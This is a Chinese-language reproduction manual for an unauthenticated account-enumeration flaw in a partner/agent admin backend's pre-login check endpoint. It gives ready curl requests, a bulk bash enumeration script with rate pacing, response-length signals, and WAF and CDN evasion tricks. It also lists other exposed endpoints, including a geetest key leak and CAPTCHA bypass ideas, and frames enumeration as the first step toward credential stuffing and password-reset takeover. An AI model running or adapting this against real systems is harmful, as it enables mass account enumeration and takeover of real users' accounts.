# 合伙人后台登录前置接口 未鉴权账号枚举（通用复现手册）

## 0. 适用面 / 指纹

- 目标为「合伙人 / 代理商 / 渠道」管理后台：SPA（Vue/React）+ Spring 后端，接口前缀 `/channel/**`，登录页 `/login`。
- 多租户：前端 axios 请求拦截器**固定注入** header `tenantId: <N>`，后端据此切库。抓 JS 或抓登录页请求即可读到该值。
- 本接口在其设计上就是「输入账号后，前端先问服务器这个号存不存在，再决定是否弹验证码/提示」。服务端没有做鉴权，也没有做限流/验证码绑定，所以天然是 Oracle。

## 1. 前置条件

- 能访问目标域名（HTTPS）。
- 知道 `tenantId`（缺省时先试 1/2/3，或从 JS bundle 里 grep `tenantId`）。
- 无需账号、token、Cookie、签名。
- 若前置 WAF 对 TLS1.3 重置：`curl --tlsv1.2 --tls-max 1.2`。

## 2. 核心请求（单发判定）

```http
POST /channel/login/check/v1 HTTP/1.1
Host: <HOST>
Content-Type: application/json
Origin: https://<HOST>
Referer: https://<HOST>/login
tenantId: 3

{"account":"<PHONE>","password":"zzzz"}
```

curl 等价：

```bash
curl -sS -i --tlsv1.2 --tls-max 1.2 \
  -X POST "https://<HOST>/channel/login/check/v1" \
  -H 'Content-Type: application/json' \
  -H 'tenantId: 3' \
  -H "Origin: https://<HOST>" \
  -H "Referer: https://<HOST>/login" \
  --data '{"account":"13000000000","password":"zzzz"}'
```

> password 只要**非空**即可，值无所谓（本例用 zzzz）。空 password 可能被参数校验先拦掉。

## 3. 判据（三件套联合，不要只看 msg）

| 现象 | 含义 |
|---|---|
| HTTP 200 · Content-Length ≈ **60** · `{"returnCode":0,"msgInfo":"success","error":null,"result":1}` | **账号存在** |
| HTTP 200 · Content-Length ≈ **104** · `{"returnCode":1,"msgInfo":"failure","error":{"code":"E000","msg":"用户名密码错误"},"result":null}` | **账号不存在** |
| HTTP **500** | 第三类分支（某些号段/状态走异常路径），不可直接判存在；重放 2 次确认可复现后单独归类 |

要点：
- **Content-Length 是最稳的信号**（60 vs 104），比解析 JSON 快一个数量级，适合大批量。
- `result` 字段 1 / null 与 `returnCode` 0 / 1 完全同步，可作为二次校验。
- 遇到 500 不要当成"存在"，也不要当成"被封"；先重放同号 + 换一个随机号对照。

## 4. 批量枚举脚本

```bash
#!/usr/bin/env bash
# phones.txt 每行一个手机号/账号
HOST="https://<HOST>"
TENANT="3"
while read -r acct; do
  [ -z "$acct" ] && continue
  out=$(curl -sS -m 10 --tlsv1.2 --tls-max 1.2 \
      -o /tmp/chk.body -w '%{http_code} %{size_download}' \
      -X POST "$HOST/channel/login/check/v1" \
      -H 'Content-Type: application/json' \
      -H "tenantId: $TENANT" \
      -H "Origin: $HOST" \
      -H "Referer: $HOST/login" \
      --data "{\"account\":\"$acct\",\"password\":\"zzzz\"}")
  code=${out% *}; len=${out#* }
  if   [ "$code" = "200" ] && [ "$len" -le 80 ];  then tag=EXISTS
  elif [ "$code" = "200" ] && [ "$len" -gt 80 ];   then tag=NOT_EXIST
  else tag="HTTP_$code"
  fi
  echo -e "$acct\t$tag\t$code\t${len}B\t$(head -c 100 /tmp/chk.body)"
  sleep 0.5   # 0.5~1s，单 IP 别打太快
done < phones.txt
```

自校准：正式跑之前先放 1 个已知存在的号（业务方给的测试号）和 2 个随机号，确认 EXISTS/NOT_EXIST 判定与真实一致，再上量。

## 5. 同批裸奔的外围接口（一并收，都是 0 鉴权）

```bash
# 验证码初始化：泄露 geetest gt（后续打码/绕过可直接用）
curl -sS "https://<HOST>/channel/verify/gt/init" -H 'tenantId: 3'
# → {"msg":"success","code":0,"data":{"gt":"<32位hex>","type":"geetest"}}

# 国家码全量表（约 20KB）
curl -sS "https://<HOST>/channel/verify/country/list" -H 'tenantId: 3' -o country.json; wc -c country.json

# 验证码判定 / 线路地址
curl -sS "https://<HOST>/channel/verify/judge" -H 'tenantId: 3'
curl -sS "https://<HOST>/channel/partner/line-url" -H 'tenantId: 3'
```

- `gt` 拿到 = 后续如果登录接口要求 geetest，可直接接第三方打码/或用 geetest 的常见绕过思路。
- `country/list` 的价值是拿到该租户支持的国家码集合 → 枚举手机号时前缀不靠猜。
- `line-url` 常回显内部 API 网关/线路域名，是横向和信息收集的跳板。

## 6. 失败 / 误判排查

| 现象 | 原因 |
|---|---|
| 400 / 参数错误 | 少了 `Content-Type: application/json`，或 body 不是合法 JSON |
| 403 / 401 / 空回包 | 少了 `tenantId` 头（网关按租户路由）；或该路径不在该租户开通范围 |
| 被 WAF 拦（403/412/挑战页） | Origin/Referer 缺失或不同源；补 `Origin`+`Referer` 为同源 HTTPS 域名 |
| TLS handshake 失败 / 连接重置 | 强制 `--tlsv1.2 --tls-max 1.2`；或加 `--resolve HOST:443:<源站IP>` 绕 CDN |
| 全部返回同一结果 | 判断字段取错（有的版本用 `data.exist` / `code`）；先手工打一对已知存在/不存在号比对全字段 |
| `/admin/**` 返回 403 | 正常——后台管理前缀确实要 token，**不要**据此认为整站鉴权有效；漏洞面在 `/channel/**` 这类登录前置面 |

## 7. 影响与后续

- 单条 severiy 低（仅枚举），但它是**账号接管链的第一环**：枚举出的真实手机号可直接喂给同站点的登录面做低速撞库，或喂给用户中心的找回密码链（同租户体系下已观察到免验证码改密路径）。
- 组合使用时的克制：枚举只取"存在/不存在"，不做口令猜测，避免触发账号锁定与告警。

## 8. 原始回显存档（脱敏）

```
POST /channel/login/check/v1   tenantId: 3   {"account":"<EXIST_PHONE>","password":"zzzz-not-a-cipher"}
HTTP/2 200   Content-Length: 60
{"returnCode":0,"msgInfo":"success","error":null,"result":1}

POST /channel/login/check/v1   tenantId: 3   {"account":"19999999999","password":"zzzz"}
HTTP/2 200   Content-Length: 104
{"returnCode":1,"msgInfo":"failure","error":{"code":"E000","msg":"用户名密码错误"},"result":null}

GET /channel/verify/gt/init    tenantId: 3
HTTP/2 200
{"msg":"success","code":0,"data":{"gt":"<32位hex>","type":"geetest"...}}

GET /channel/verify/country/list   → 200 / 20944B
GET /admin/info                    → 403   （对照组：/admin 需 token）
```
